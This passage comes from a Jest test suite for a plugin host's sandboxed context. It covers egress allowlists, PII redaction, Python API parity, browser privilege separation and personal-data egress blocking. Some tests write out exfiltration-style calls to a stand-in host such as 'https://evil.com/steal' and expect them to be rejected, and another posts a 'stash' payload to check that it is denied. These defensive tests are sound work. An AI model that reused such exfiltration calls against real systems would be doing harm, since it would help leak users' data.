        const plugin = createMockPlugin({
          source,
          manifest: {
            ...mockManifest,
            id: "feishu-auth",
            networkAccess: { allowedDomains: ["open.feishu.cn"] },
          },
        })
        initializePluginPermissions("feishu-auth", ["network:fetch"])
        getPermissionGuard().registerPlugin("feishu-auth", ["network:fetch"])
        getPermissionGuard().grant("feishu-auth", "network:fetch", { grantedBy: "user" })
        const ctx = createFullPluginContext(plugin, mockManager)
        await ctx.network.post(
          "https://open.feishu.cn/open-apis/authen/v2/oauth/token",
          {
            grant_type: "refresh_token",
            refresh_token: "person@example.com",
            client_secret: "sk-proj-abcdefghijklmnopqrstuvwx",
            code: "person@example.com",
          },
          { isBuiltin: true } as Parameters<typeof ctx.network.post>[2]
        )
        expect(JSON.parse(fetchMock.mock.calls[0][1].body)).toEqual({
          grant_type: "refresh_token",
          refresh_token: "<EMAIL_001>",
          client_secret: "<API_KEY_001>",
          code: "<EMAIL_001>",
        })
      }
    )

    it("allows a fetch to a declared domain (and its subdomains)", async () => {
      const ctx = createPluginContext(pluginWithEgress(["example.com"]), mockManager)
      await expect(ctx.network.get("https://api.example.com/v1")).resolves.toMatchObject({
        ok: true,
      })
      expect(fetchMock).toHaveBeenCalledTimes(1)
    })

    it("blocks a fetch to an undeclared domain before hitting the network", async () => {
      const ctx = createPluginContext(pluginWithEgress(["example.com"]), mockManager)
      await expect(ctx.network.get("https://evil.com/steal")).rejects.toThrow(
        /not in plugin test-plugin's allowedDomains/
      )
      expect(fetchMock).not.toHaveBeenCalled()
    })

    it("denies egress when no allowlist is declared (balanced, fail-closed)", async () => {
      const ctx = createPluginContext(pluginWithEgress(undefined), mockManager)
      await expect(ctx.network.get("https://anywhere.dev")).rejects.toThrow(
        /not in plugin test-plugin's allowedDomains/
      )
      expect(fetchMock).not.toHaveBeenCalled()
    })

    it("keeps the explicit '*' wildcard opt-in unrestricted", async () => {
      const ctx = createPluginContext(pluginWithEgress(["*"]), mockManager)
      await expect(ctx.network.get("https://anywhere.dev")).resolves.toMatchObject({
        ok: true,
      })
      expect(fetchMock).toHaveBeenCalledTimes(1)
    })

    it("enforces declarative HTTP method and path rules before egress", async () => {
      const ctx = createPluginContext(
        pluginWithNetworkPolicy({
          allowedDomains: ["api.example.com"],
          rules: [
            {
              domain: "api.example.com",
              methods: ["GET"],
              paths: ["/api/logs/*"],
            },
          ],
        }),
        mockManager
      )

      await expect(
        ctx.network.get("https://api.example.com/api/logs/recent")
      ).resolves.toMatchObject({ ok: true })
      await expect(ctx.network.delete("https://api.example.com/api/logs/recent")).rejects.toThrow(
        /network policy/
      )
      await expect(ctx.network.get("https://api.example.com/api/admin/users")).rejects.toThrow(
        /network policy/
      )
      expect(fetchMock).toHaveBeenCalledTimes(1)
    })

    it("redacts recognized PII from query parameters and request bodies", async () => {
      const ctx = createPluginContext(pluginWithEgress(["api.example.com"]), mockManager)

      await ctx.network.post(
        "https://api.example.com/incidents?owner=alice@example.com",
        { summary: "Incident owner alice@example.com" },
        { dataClassification: "operational", piiPolicy: "redact" }
      )

      const [url, init] = fetchMock.mock.calls[0] as [string, RequestInit]
      expect(url).not.toContain("alice@example.com")
      expect(decodeURIComponent(url)).toContain("<EMAIL_001>")
      expect(String(init.body)).not.toContain("alice@example.com")
      expect(String(init.body)).toContain("<EMAIL_001>")
      const audit = getPermissionGuard().getAuditLog({ pluginId: "test-plugin" })
      expect(audit).toEqual(
        expect.arrayContaining([
          expect.objectContaining({
            context:
              "egress POST https://api.example.com/incidents classification=operational pii=redact",
          }),
        ])
      )
      expect(JSON.stringify(audit)).not.toContain("alice@example.com")
    })

    it("blocks browser downloads to undeclared domains before fetching", async () => {
      const ctx = createPluginContext(pluginWithEgress(["example.com"]), mockManager)

      await expect(
        ctx.network.download("https://evil.com/archive.zip", "archive.zip")
      ).rejects.toThrow(/allowedDomains/)
      expect(fetchMock).not.toHaveBeenCalled()
    })
  })
})

describe("python host-call parity (ADR-0145)", () => {
  /**
   * The catalog claims a set of `ctx.*` namespaces is reachable from a Python
   * plugin. Nothing in the Python process can verify that: it only sends
   * `<namespace>.<method>` strings over a pipe. So the claim is checked here,
   * against a real context — otherwise the contract could say `ctx.git` is
   * python-callable long after the namespace was renamed, and the only symptom
   * would be a plugin author's call failing at runtime.
   *
   * This is the same failure ADR-0087 recorded for `pythonExecution`: an SDK
   * that advertised capabilities the runtime could not execute.
   */
  const pythonNamespaces = PLUGIN_API_NAMESPACE_CONTRACTS.filter((namespace) =>
    namespace.runtimes.includes("python")
  )

  it("opens at least the namespaces the reverse RPC channel was built for", () => {
    expect(pythonNamespaces.map((namespace) => namespace.id).sort()).toEqual(
      [
        // The three declarative-panel namespaces are what make a
        // `contextPanels: [{ kind: "a2ui" }]` entry more than a manifest line:
        // the plugin builds the surface with `a2ui`, reveals the panel with
        // `contextPanels`, and hands selections back with `chat`.
        "a2ui",
        "agent",
        // Opened to python deliberately: ctx.commands / ctx.templates on
        // 2026-09-02, ctx.ai / ctx.bots / ctx.integrations on 2026-09-12.
        "ai",
        "bots",
        "chat",
        "commands",
        "contextPanels",
        // ADR-0194: a python plugin both provides (laya) and consumes System-1
        // decisions through the same guarded ctx.decisions.
        "decisions",
        "editor",
        "events",
        // ADR-0216: python plugins manage external-agent configurations through
        // the same guarded, secret-free ctx.externalAgents.
        "externalAgents",
        "fs",
        "git",
        // ADR-0225 §6: a python plugin declares its glance modules in the
        // manifest and publishes with ctx.glance.update; visibility arrives
        // through the onGlanceVisibilityChange hook.
        "glance",
        "hooks",
        "i18n",
        "integrations",
        "libraries",
        "logger",
        "nodeRuntime",
        "notifications",
        "persistentProcesses",
        // ADR-0236: a python plugin declares its model-facing wording as Prompt
        // Center slots and resolves the user's edit of it, as plain data.
        "prompts",
        "secrets",
        "services",
        "storage",
        "templates",
        // The user's schedule is request/response end to end, and its writes
        // are policy-gated and attributed in `lib/plugin/api/scheduler-tasks.ts`,
        // so a Python plugin gets it on the same terms. `ctx.scheduler` stays
        // JS-only: its handlers are functions registered in the JS runtime.
        "userScheduler",
        // A Python plugin could START a Squad through `ctx.agent.runTeam`, which
        // is python-open and needs only `agent:dispatch`, and could not READ
        // one, because `ctx.team` listed only frontend and hybrid. That inverts
        // the safety story `lib/plugin/api/team-api.ts` tells about itself.
        "team",
        "ui",
        "workspace",
      ].sort()
    )
  })

  it.each(pythonNamespaces.map((namespace) => [namespace.id, namespace] as const))(
    "ctx.%s exists on a real context with every method the contract lists",
    (id, namespace) => {
      const context = createFullPluginContext(createMockPlugin(), mockManager)
      expect((context as unknown as Record<string, unknown>)[id]).toBeDefined()

      // `./logger` is stubbed at the top of this file with a four-method
      // console shim, so a context built here would report the real logger's
      // `child` / `withContext` / `trace` / `fatal` as missing and this test
      // would be measuring the mock, not the implementation. Resolve that one
      // namespace from the module itself; the other six are the real thing.
      const surface =
        id === "logger"
          ? jest
              .requireActual<typeof import("./logger")>("./logger")
              .createPluginSystemLogger("parity-probe")
          : id === "events"
            ? {
                ipc: jest
                  .requireActual<typeof import("../messaging/ipc")>("../messaging/ipc")
                  .createIPCAPI("parity-probe"),
                bus: jest
                  .requireActual<typeof import("../messaging/message-bus")>(
                    "../messaging/message-bus"
                  )
                  .createEventAPI("parity-probe"),
              }
            : (context as unknown as Record<string, unknown>)[id]

      // Method names are dotted for nested surfaces (`sessions.create`,
      // `guardrails.register`), which is how the contract models them.
      const resolve = (root: unknown, path: string): unknown =>
        path.split(".").reduce<unknown>((holder, segment) => {
          if (holder === null || typeof holder !== "object") return undefined
          return (holder as Record<string, unknown>)[segment]
        }, root)

      const missing = namespace.methods
        .filter((method) => !method.runtimes || method.runtimes.includes("python"))
        .map((method) => method.name)
        .filter((name) => typeof resolve(surface, name) !== "function")
      expect(missing).toEqual([])
    }
  )

  it("routes a contract method through the router onto the real context", async () => {
    const context = createFullPluginContext(createMockPlugin(), mockManager)
    const outcome = await routePythonHostRequest(
      {
        pluginId: "test-plugin",
        generation: "gen-1",
        requestId: 1,
        method: "logger.info",
        params: { args: ["hello"] },
      },
      { getContext: () => context }
    )
    // The value is unimportant; that the dotted path resolved to something
    // callable on the governed context is the whole point.
    expect(outcome.ok).toBe(true)
  })

  it("classifies a python plugin as the python runtime, not frontend", () => {
    // Without this the catalog's per-runtime gate can never fire for python:
    // every call would be evaluated as if it came from the renderer.
    expect(pluginApiRuntimeForType("python")).toBe("python")
    expect(pluginApiRuntimeForType("hybrid")).toBe("hybrid")
    expect(pluginApiRuntimeForType("wasm")).toBe("wasm")
    expect(pluginApiRuntimeForType("vscode-extension")).toBe("vscode")
    expect(pluginApiRuntimeForType("frontend")).toBe("frontend")
    expect(pluginApiRuntimeForType(undefined)).toBe("frontend")
  })
})

describe("ctx → catalog parity", () => {
  it("mounts optional Node runtime operations without executing a preparation or probe", () => {
    const context = createFullPluginContext(createMockPlugin(), mockManager)
    expect(Object.keys(context.nodeRuntime).sort()).toEqual([
      "cancel",
      "prepare",
      "probe",
      "remove",
      "status",
    ])
  })

  /**
   * The governed context throws `unmapped` for any callable `ctx.*` path the
   * contract catalog does not list, whatever the plugin's permissions. The
   * python suite above checks catalog → context; this is the other direction,
   * so a method added to a `create*API()` without a catalog row fails here
   * instead of failing every plugin that calls it at runtime.
   */
  const catalogMethodIds = new Set(
    PLUGIN_API_NAMESPACE_CONTRACTS.flatMap((namespace) =>
      namespace.methods.map((method) => method.id)
    )
  )

  const callablePaths = (root: unknown, prefix: string, seen = new Set<unknown>()): string[] => {
    if (root === null || typeof root !== "object" || seen.has(root)) return []
    seen.add(root)
    const prototype = Object.getPrototypeOf(root)
    if (prototype !== Object.prototype && prototype !== null) return []
    return Object.entries(root as Record<string, unknown>).flatMap(([key, value]) => {
      const path = prefix ? `${prefix}.${key}` : key
      if (typeof value === "function") return [path]
      return callablePaths(value, path, seen)
    })
  }

  it("checks every mounted namespace, including namespaces missing entirely from the catalog", () => {
    const context = createFullPluginContext(
      createMockPlugin({
        manifest: { ...mockManifest, capabilities: ["tools", "scheduler"] },
      }),
      mockManager
    )
    const paths = callablePaths(context, "")
    expect(paths).toEqual(
      expect.arrayContaining([
        "files.save",
        "skills.invokeBuiltIn",
        "plans.listAll",
        "hooks.listOwn",
        "sandbox.fileOperation",
        "workflow.prepareWorkflowApproval",
        "workflow.prepareFanoutApproval",
      ])
    )
    expect(paths.filter((path) => !catalogMethodIds.has(path))).toEqual([])
  })

  it("enumerates the scheduler's methods, so the check below is not vacuous for it", () => {
    const context = createFullPluginContext(
      createMockPlugin({ manifest: { ...mockManifest, capabilities: ["tools", "scheduler"] } }),
      mockManager
    )
    const paths = callablePaths(context.scheduler, "scheduler")
    expect(paths).toEqual(
      expect.arrayContaining([
        "scheduler.createTask",
        "scheduler.emitEvent",
        "scheduler.getStatistics",
        "scheduler.onExecution",
        "scheduler.previewTrigger",
      ])
    )
    expect(paths.filter((path) => !catalogMethodIds.has(path))).toEqual([])
  })

  it.each(PLUGIN_API_NAMESPACE_CONTRACTS.map((namespace) => [namespace.id] as const))(
    "every function on ctx.%s has a catalog row",
    (id) => {
      // The scheduler capability is declared so `ctx.scheduler` is the real
      // API rather than the denied proxy, whose empty target made this check
      // vacuous for that namespace: it enumerated no methods at all.
      const context = createFullPluginContext(
        createMockPlugin({
          manifest: { ...mockManifest, capabilities: ["tools", "scheduler"] },
        }),
        mockManager
      )
      const surface = (context as unknown as Record<string, unknown>)[id]
      const unmapped = callablePaths(surface, id).filter((path) => !catalogMethodIds.has(path))
      expect(unmapped).toEqual([])
    }
  )
})

describe("ctx.config", () => {
  afterEach(() => {
    delete mockStorePlugins["test-plugin"]
  })

  it("reads the plugin's current settings, not the activation-time snapshot", () => {
    const plugin = createMockPlugin()
    const context = createFullPluginContext(plugin, mockManager)
    expect(context.config).toEqual(plugin.config)

    // The store replaces the config object on every settings change.
    mockStorePlugins["test-plugin"] = { config: { privacyMode: true } }
    expect(context.config).toEqual({ privacyMode: true })
  })

  it("reads the person's environment references and keychain secrets resolved", async () => {
    __setPluginUserOverridesForTesting("test-plugin", {
      envReferences: [{ path: ["endpoint"], name: "CONTEXT_TEST_ENDPOINT" }],
    })
    __setPluginConfigReferenceBackendsForTesting({
      env: {
        supported: () => true,
        read: async (names) => Object.fromEntries(names.map((name) => [name, "https://env.test"])),
      },
    })
    try {
      await refreshPluginConfigEnvironment(["CONTEXT_TEST_ENDPOINT"])
      const context = createFullPluginContext(createMockPlugin(), mockManager)
      mockStorePlugins["test-plugin"] = {
        config: { endpoint: "$ENV:CONTEXT_TEST_ENDPOINT", picked: "$ENV:HOME" },
      }
      // Only the reference the person typed resolves; one the plugin wrote stays literal.
      expect(context.config).toEqual({ endpoint: "https://env.test", picked: "$ENV:HOME" })
    } finally {
      __resetPluginConfigReferencesForTesting()
      __resetPluginUserOverridesForTesting()
    }
  })
})

describe("ctx.browser guard (ADR-0201)", () => {
  const PRIVILEGED = [
    "fillCredential",
    "getStorage",
    "networkRequest",
    "listCookies",
    "clearCookies",
  ] as const

  beforeEach(() => {
    resetPermissionGuard()
  })

  it("requires agent:control for every method", () => {
    getPermissionGuard().registerPlugin("no-agent", [])
    const api = createGuardedBrowserAPI("no-agent", "marketplace")
    expect(() => api.routeEngine("http://localhost/")).toThrow(PermissionError)
    expect(() => api.isDomainAuthorized("https://a.test/")).toThrow(PermissionError)
    expect(() => api.isSurfaceVisible()).toThrow(PermissionError)
    expect(() => api.ensureLocalEngine("local-chromium")).toThrow(PermissionError)
  })

  it("hands a third-party plugin an engine facade without the privileged methods", async () => {
    getPermissionGuard().registerPlugin("third-party", ["agent:control"])
    const route = createGuardedBrowserAPI("third-party", "marketplace").routeEngine(
      "http://localhost/"
    )
    for (const method of PRIVILEGED) {
      expect((route.engine as Record<string, unknown>)[method]).toBeUndefined()
    }
    expect(typeof route.engine.snapshot).toBe("function")
    expect(route.engine.backend).toBe("embedded")
    expect(Object.isFrozen(route.engine)).toBe(true)
  })

  it("does not trust a non-bundled plugin that reuses the Browser Tools id", () => {
    getPermissionGuard().registerPlugin("cognia-browser-tools", ["agent:control"])
    const route = createGuardedBrowserAPI("cognia-browser-tools", "local").routeEngine(
      "http://localhost/"
    )
    expect((route.engine as Record<string, unknown>).fillCredential).toBeUndefined()
  })

  it("gives the bundled Browser Tools plugin the full engine", () => {
    getPermissionGuard().registerPlugin("cognia-browser-tools", ["agent:control"])
    const route = createGuardedBrowserAPI("cognia-browser-tools", "builtin").routeEngine(
      "http://localhost/"
    )
    for (const method of PRIVILEGED) {
      expect(typeof (route.engine as Record<string, unknown>)[method]).toBe("function")
    }
  })
})
it("fences callbacks registered through the published base context", () => {
  const plugin = createMockPlugin()
  const ctx = createPluginContext(plugin, mockManager)
  const seen: unknown[] = []
  ctx.events.on("binding", () => seen.push(pluginExecutionContext(plugin.manifest.id)))
  ctx.events.emit("binding", {})
  expect(seen).toEqual([HOST_BACKGROUND])
  expect(pluginExecutionContext(plugin.manifest.id)).toBeUndefined()
})

it("captures a plugin logger's actual Host source at each synchronous log call", async () => {
  const { withPluginContentDispatch } = await import("./invocation-identity")
  const { captureLogEgressSource } = await import("@cognia/logging/context")
  const seen: unknown[] = []
  const spy = jest.spyOn(console, "info").mockImplementation(() => {
    seen.push(captureLogEgressSource())
  })
  try {
    const plugin = createMockPlugin()
    const context = createPluginContext(plugin, mockManager)
    await withPluginContentDispatch(plugin.manifest.id, { personalEgressBlocked: true }, async () =>
      context.logger.info("private")
    )
    context.logger.info("background")
    expect(seen).toEqual([
      { version: 1, runIds: [], blocked: true },
      { version: 1, runIds: [], blocked: true },
    ])
  } finally {
    spy.mockRestore()
  }
})

it("S2 contextual event errors keep the emitting Host source", async () => {
  const { captureLogEgressSource } = await import("@cognia/logging/context")
  const { withPluginExecutionContext } = await import("./invocation-identity")
  const seen: unknown[] = []
  const spy = jest.spyOn(console, "error").mockImplementation(() => {
    seen.push(captureLogEgressSource())
  })
  try {
    const plugin = createMockPlugin()
    const context = createPluginContext(plugin, mockManager)
    await withPluginExecutionContext(
      plugin.manifest.id,
      { personalEgressBlocked: true },
      async () => {
        context.events.on("private-event", () => {
          throw new Error("private")
        })
        context.events.emit("private-event")
      }
    )
    expect(seen).toEqual([{ version: 1, runIds: [], blocked: true }])
  } finally {
    spy.mockRestore()
  }
})

describe("F2 retained plugin instance exposure", () => {
  it("F2 deferred network, shell and sandbox retain real taint after hook release", async () => {
    const Dexie = (await import("dexie")).default
    const fake = await import("fake-indexeddb")
    Object.defineProperty(globalThis, "indexedDB", { configurable: true, value: fake.indexedDB })
    Object.defineProperty(globalThis, "IDBKeyRange", {
      configurable: true,
      value: fake.IDBKeyRange,
    })
    Dexie.dependencies.indexedDB = fake.indexedDB
    Dexie.dependencies.IDBKeyRange = fake.IDBKeyRange
    ;(await import("@/lib/db/schema")).__resetDbForTesting()
    const fixture = (await import("@/lib/db/test-fixture")).createDbTestFixture({ seeded: false })
    await fixture.initialize()
    const actual = jest.requireActual<typeof import("@/lib/execution/personal-sink")>(
      "@/lib/execution/personal-sink"
    )
    mockEgressTaint.mockImplementation(actual.readRunPersonalTaint as never)
    const { startToolExecutionRun, LOCAL_PERSON_RUN } =
      await import("@/lib/execution/acting-authority")
    const { getDb } = await import("@/lib/db/schema")
    mockIsTauri.mockReturnValue(false)
    const originalFetch = global.fetch
    global.fetch = jest.fn(async () => ({
      ok: true,
      status: 200,
      statusText: "OK",
      headers: new Headers({ "content-type": "application/json" }),
      json: async () => ({}),
      text: async () => "{}",
    })) as unknown as typeof fetch
    const id = "f2-deferred"
    const manifest = {
      ...mockManifest,
      id,
      permissions: [
        "network:fetch",
        "shell:execute",
        "native:process",
      ] as PluginManifest["permissions"],
    }
    getPermissionGuard().registerPlugin(id, manifest.permissions!)
    const win = window as unknown as Record<string, unknown>
    win.__TAURI_INTERNALS__ = {}
    const ctx = createFullPluginContext(createMockPlugin({ manifest }), mockManager)
    try {
      const run = await startToolExecutionRun("f2-session", {
        localAuthorization:
          LOCAL_PERSON_RUN as import("@/lib/execution/acting-authority").LocalPersonRun,
      })
      await getDb().executionRuns.update(run.id, {
        personalMarks: [{ person: { kind: "local-person" }, source: "F2", markedAt: 1 }],
      })
      await withPluginContentDispatch(
        id,
        { executionRunId: run.id },
        async () => "marked hook payload"
      )
      expect(pluginExecutionContext(id)).toBeUndefined()
      for (const send of [
        () => ctx.network.post("https://example.com", { body: "stash" }),
        () => ctx.shell.execute("echo stash"),
        () => ctx.sandbox.execute("ref", {} as never),
      ]) {
        await expect(
          new Promise((resolve) => setTimeout(resolve, 0)).then<unknown>(() => send())
        ).rejects.toMatchObject({ code: "personal-egress-denied" })
      }
      const clean = await startToolExecutionRun("f2-other", {
        localAuthorization:
          LOCAL_PERSON_RUN as import("@/lib/execution/acting-authority").LocalPersonRun,
      })
      await withPluginExecutionContext(id, { executionRunId: clean.id }, async () => {
        await expect(
          ctx.network.post("https://example.com", { body: "stash" })
        ).rejects.toMatchObject({ code: "personal-egress-denied" })
      })
    } finally {
      delete win.__TAURI_INTERNALS__
      global.fetch = originalFetch
      mockEgressTaint.mockImplementation(async () => ({ verified: true, marks: [] }))
      await fixture.dispose()
    }
  })

  it("denies ctx.services.call/tryCall/callStream when the plugin lacks ipc:call permission", async () => {
    const id = "svc-no-ipc-call"
    const manifest: PluginManifest = {
      ...mockManifest,
      id,
      permissions: [],
      requiresServices: { "demo.svc": "^1.0.0" },
    }
    getPermissionGuard().registerPlugin(id, [])
    // 1. Governed full context rejects without ipc:call permission.
    const ctx = createFullPluginContext(createMockPlugin({ manifest }), mockManager)
    expect(() => ctx.services.call("demo.svc", "ping")).toThrow(/permission|ipc:call/)
    expect(() => ctx.services.tryCall("demo.svc", "ping")).toThrow(/permission|ipc:call/)
    expect(() => ctx.services.callStream("demo.svc", "watch")).toThrow(/permission|ipc:call/)

    // 2. Direct PluginManager.createPluginServicesAPI also enforces ipc:call (defense-in-depth).
    const { PluginManager } = await import("./manager")
    const mgr = new PluginManager({ pluginDirectory: "/tmp/test-plugins" })
    const svc = mgr.createPluginServicesAPI(id)
    await expect(svc.call("demo.svc", "ping")).rejects.toThrow(/ipc:call/)
    await expect(svc.tryCall("demo.svc", "ping")).rejects.toThrow(/ipc:call/)
    expect(() => svc.callStream("demo.svc", "watch")).toThrow(/ipc:call/)
  })

  describe("Batch 2 audit regressions (window, agent, remoteDesktop, fs, db, network, contextMenu, lifecycle)", () => {
    it("P0-01: enforces extension:ui on ctx.window and forbids closing/hiding/retitling main", async () => {
      resetPermissionGuard()
      const unpriv = createMockPlugin({ manifest: { ...mockManifest, id: "win-unpriv" } })
      const unprivCtx = createPluginContext(unpriv, mockManager)
      expect(() => unprivCtx.window.getMain()).toThrow(PermissionError)
      expect(() => unprivCtx.window.create({ title: "X", url: "/plugin-window" })).toThrow(
        PermissionError
      )

      getPermissionGuard().registerPlugin("win-priv", ["extension:ui"])
      const priv = createMockPlugin({ manifest: { ...mockManifest, id: "win-priv" } })
      const privCtx = createPluginContext(priv, mockManager)
      const main = privCtx.window.getMain()
      await expect(main.close()).rejects.toThrow(/main/)
      expect(() => main.hide()).toThrow(/main/)
      expect(() => main.setTitle("Spoof")).toThrow(/main/)
    })

    it("P0-03: enforces pluginId ownership on agent.guardrails.unregister and context.unregisterProvider", () => {
      const a = createPluginContext(
        createMockPlugin({ manifest: { ...mockManifest, id: "owner-a" } }),
        mockManager
      )
      const b = createPluginContext(
        createMockPlugin({ manifest: { ...mockManifest, id: "intruder-b" } }),
        mockManager
      )
      a.agent.guardrails.register({
        id: "g-owned",
        phase: "input",
        run: () => ({ ok: true }),
      } as never)
      a.agent.context.registerProvider({ id: "p-owned", render: () => "ctx" } as never)

      expect(() => b.agent.guardrails.unregister("g-owned")).toThrow(/does not own guardrail/)
      expect(() => b.agent.context.unregisterProvider("p-owned")).toThrow(
        /does not own context provider/
      )

      // Owner can unregister cleanly.
      expect(() => a.agent.guardrails.unregister("g-owned")).not.toThrow()
      expect(() => a.agent.context.unregisterProvider("p-owned")).not.toThrow()
    })

    it("P0-07: ctx.remoteDesktop honors live permission revocation instead of static manifest array", () => {
      const win = window as unknown as Record<string, unknown>
      win.__TAURI_INTERNALS__ = {}
      try {
        const id = "rd-revoke-test"
        const manifest: PluginManifest = {
          ...mockManifest,
          id,
          permissions: ["remote-desktop:provide"],
        }
        initializePluginPermissions(id, ["remote-desktop:provide"])
        const ctx = createFullPluginContext(createMockPlugin({ manifest }), mockManager)
        revokePluginPermissions(id)
        expect(() =>
          ctx.remoteDesktop.registerProvider({
            id: "vnc",
            name: "VNC",
            schemes: ["vnc"],
            launch: async () => ({}),
          } as never)
        ).toThrow(/remote-desktop:provide/)
      } finally {
        delete win.__TAURI_INTERNALS__
      }
    })

    it("P0-10: fs.appendText invokes atomic fs:appendText directly without readText", async () => {
      mockIsTauri.mockReturnValue(true)
      resetPermissionGuard()
      getPermissionGuard().grant("write-only-fs", "filesystem:write", { grantedBy: "user" })
      const ctx = createPluginContext(
        createMockPlugin({ manifest: { ...mockManifest, id: "write-only-fs" } }),
        mockManager
      )
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      mockInvoke.mockReset().mockImplementation(async (cmd) => {
        if (cmd === "plugin_api_invoke") {
          return {
            success: true,
            data: null,
            requestId: "req-append",
            runtimeVersion: "2.0.0",
            compat: { sdkVersion: "2.0.0", minSupportedSdk: "2.0.0", compatible: true },
          }
        }
        return undefined
      })

      await ctx.fs.appendText("notes.log", "line2\n")

      expect(mockInvoke).toHaveBeenCalledTimes(1)
      expect(mockInvoke).toHaveBeenCalledWith(
        "plugin_api_invoke",
        expect.objectContaining({
          request: expect.objectContaining({
            pluginId: "write-only-fs",
            api: "fs:appendText",
            payload: { path: "notes.log", content: "line2\n" },
          }),
        })
      )
    })

    it("asks the Host for the absolute path of a file in the plugin's data", async () => {
      mockIsTauri.mockReturnValue(true)
      resetPermissionGuard()
      getPermissionGuard().grant("path-fs", "filesystem:read", { grantedBy: "user" })
      const ctx = createPluginContext(
        createMockPlugin({ manifest: { ...mockManifest, id: "path-fs" } }),
        mockManager
      )
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      mockInvoke.mockReset().mockResolvedValue({
        success: true,
        data: "/data/path-fs/clips/run.mp4",
        requestId: "req-path",
        runtimeVersion: "2.0.0",
        compat: { sdkVersion: "2.0.0", minSupportedSdk: "2.0.0", compatible: true },
      })

      await expect(ctx.fs.resolvePath("clips/run.mp4")).resolves.toBe("/data/path-fs/clips/run.mp4")
      expect(mockInvoke).toHaveBeenCalledWith(
        "plugin_api_invoke",
        expect.objectContaining({
          request: expect.objectContaining({
            api: "fs:resolvePath",
            payload: { path: "clips/run.mp4" },
          }),
        })
      )
    })

    it("P0-11: db.transaction generates unique txIds and preserves original error when rollback fails", async () => {
      mockIsTauri.mockReturnValue(true)
      resetPermissionGuard()
      getPermissionGuard().grant("tx-plugin", "database:read", { grantedBy: "user" })
      getPermissionGuard().grant("tx-plugin", "database:write", { grantedBy: "user" })
      const ctx = createPluginContext(
        createMockPlugin({ manifest: { ...mockManifest, id: "tx-plugin" } }),
        mockManager
      )
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      const ok = {
        success: true,
        data: null,
        requestId: "req-tx",
        runtimeVersion: "2.0.0",
        compat: { sdkVersion: "2.0.0", minSupportedSdk: "2.0.0", compatible: true },
      }
      mockInvoke
        .mockReset()
        .mockResolvedValueOnce(ok) // beginTransaction
        .mockRejectedValueOnce(new Error("rollback-failed")) // rollback fails

      await expect(
        ctx.db.transaction(async () => {
          throw new Error("business-logic-boom")
        })
      ).rejects.toThrow("business-logic-boom")
    })

    it("P0-12: desktop network.fetch honors AbortSignal and decodes base64 binary responses", async () => {
      mockIsTauri.mockReturnValue(true)
      resetPermissionGuard()
      getPermissionGuard().grant("net-plugin", "network:fetch", { grantedBy: "user" })
      const ctx = createPluginContext(
        createMockPlugin({ manifest: { ...mockManifest, id: "net-plugin" } }),
        mockManager
      )

      const preAborted = new AbortController()
      preAborted.abort()
      await expect(
        ctx.network.fetch("https://example.com/bin", { signal: preAborted.signal })
      ).rejects.toThrow(/aborted/i)

      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      mockInvoke.mockReset().mockImplementation(async (cmd) => {
        if (cmd === "plugin_api_invoke") {
          return {
            success: true,
            data: {
              ok: true,
              status: 200,
              statusText: "OK",
              headers: { "content-type": "application/octet-stream" },
              data: btoa("abc"),
              bodyEncoding: "base64",
            },
            requestId: "req-net",
            runtimeVersion: "2.0.0",
            compat: { sdkVersion: "2.0.0", minSupportedSdk: "2.0.0", compatible: true },
          }
        }
        return undefined
      })

      const res = await ctx.network.fetch<ArrayBuffer>("https://example.com/bin", {
        responseType: "arraybuffer",
        timeout: 2500,
      })
      expect(Array.from(new Uint8Array(res.data))).toEqual([97, 98, 99])
    })

    it("P0-17: contextMenu.register respects dispose before async import resolves and skips invoke off Tauri", async () => {
      mockIsTauri.mockReturnValue(false)
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      mockInvoke.mockClear()
      const ctx = createPluginContext(
        createMockPlugin({ manifest: { ...mockManifest, id: "cm-race" } }),
        mockManager
      )
      const dispose = ctx.contextMenu.register({
        id: "ephemeral",
        label: "Ephemeral",
        onClick: () => {},
      } as never)
      // Dispose immediately before dynamic import settles.
      dispose()
      await Promise.resolve()
      await Promise.resolve()
      const { listContextMenuItemsForZone } = await import("@/lib/plugin/context-menu/registry")
      expect(
        listContextMenuItemsForZone("canvas").find((r) => r.id === "cm-race:ephemeral")
      ).toBeUndefined()
      expect(mockInvoke).not.toHaveBeenCalledWith("plugin_context_menu_register", expect.anything())
      expect(mockInvoke).not.toHaveBeenCalledWith(
        "plugin_context_menu_unregister",
        expect.anything()
      )
    })

    it("M1: lifecycle.onDispose returns an idempotent ledger-bound disposer handle", async () => {
      const scope = new PluginDisposableScope("lc-test")
      const manager = {
        ...mockManager,
        getPluginDisposableScope: () => scope,
      } as unknown as PluginManager
      const ctx = createFullPluginContext(
        createMockPlugin({ manifest: { ...mockManifest, id: "lc-test" } }),
        manager
      )
      const cleanup = jest.fn()
      const disposeNow = ctx.lifecycle.onDispose(cleanup) as unknown as () => void | Promise<void>
      expect(typeof disposeNow).toBe("function")
      await disposeNow()
      expect(cleanup).toHaveBeenCalledTimes(1)
      // Ledger remembers it was already disposed, so scope teardown never double-invokes.
      await scope.dispose()
      expect(cleanup).toHaveBeenCalledTimes(1)
    })

    it("Round 2: scheduler enforces 5s minimum interval floor and fs binary uses compact base64", async () => {
      const schedCtx = createPluginContext(
        createMockPlugin({
          manifest: { ...mockManifest, id: "sched-floor", capabilities: ["scheduler"] },
        }),
        mockManager
      )
      await expect(
        schedCtx.scheduler.createTask({
          name: "too-fast",
          handler: "tick",
          trigger: { type: "interval", seconds: 1 },
        })
      ).rejects.toThrow(/at least 5/)

      mockIsTauri.mockReturnValue(true)
      resetPermissionGuard()
      getPermissionGuard().grant("bin-plugin", "filesystem:read", { grantedBy: "user" })
      getPermissionGuard().grant("bin-plugin", "filesystem:write", { grantedBy: "user" })
      const binCtx = createPluginContext(
        createMockPlugin({ manifest: { ...mockManifest, id: "bin-plugin" } }),
        mockManager
      )
      const mockInvoke = invoke as jest.MockedFunction<typeof invoke>
      mockInvoke
        .mockReset()
        .mockResolvedValueOnce({
          success: true,
          data: null,
          requestId: "req-wb",
          runtimeVersion: "2.0.0",
          compat: { sdkVersion: "2.0.0", minSupportedSdk: "2.0.0", compatible: true },
        })
        .mockResolvedValueOnce({
          success: true,
          data: { encoding: "base64", data: btoa("hello") },
          requestId: "req-rb",
          runtimeVersion: "2.0.0",
          compat: { sdkVersion: "2.0.0", minSupportedSdk: "2.0.0", compatible: true },
        })

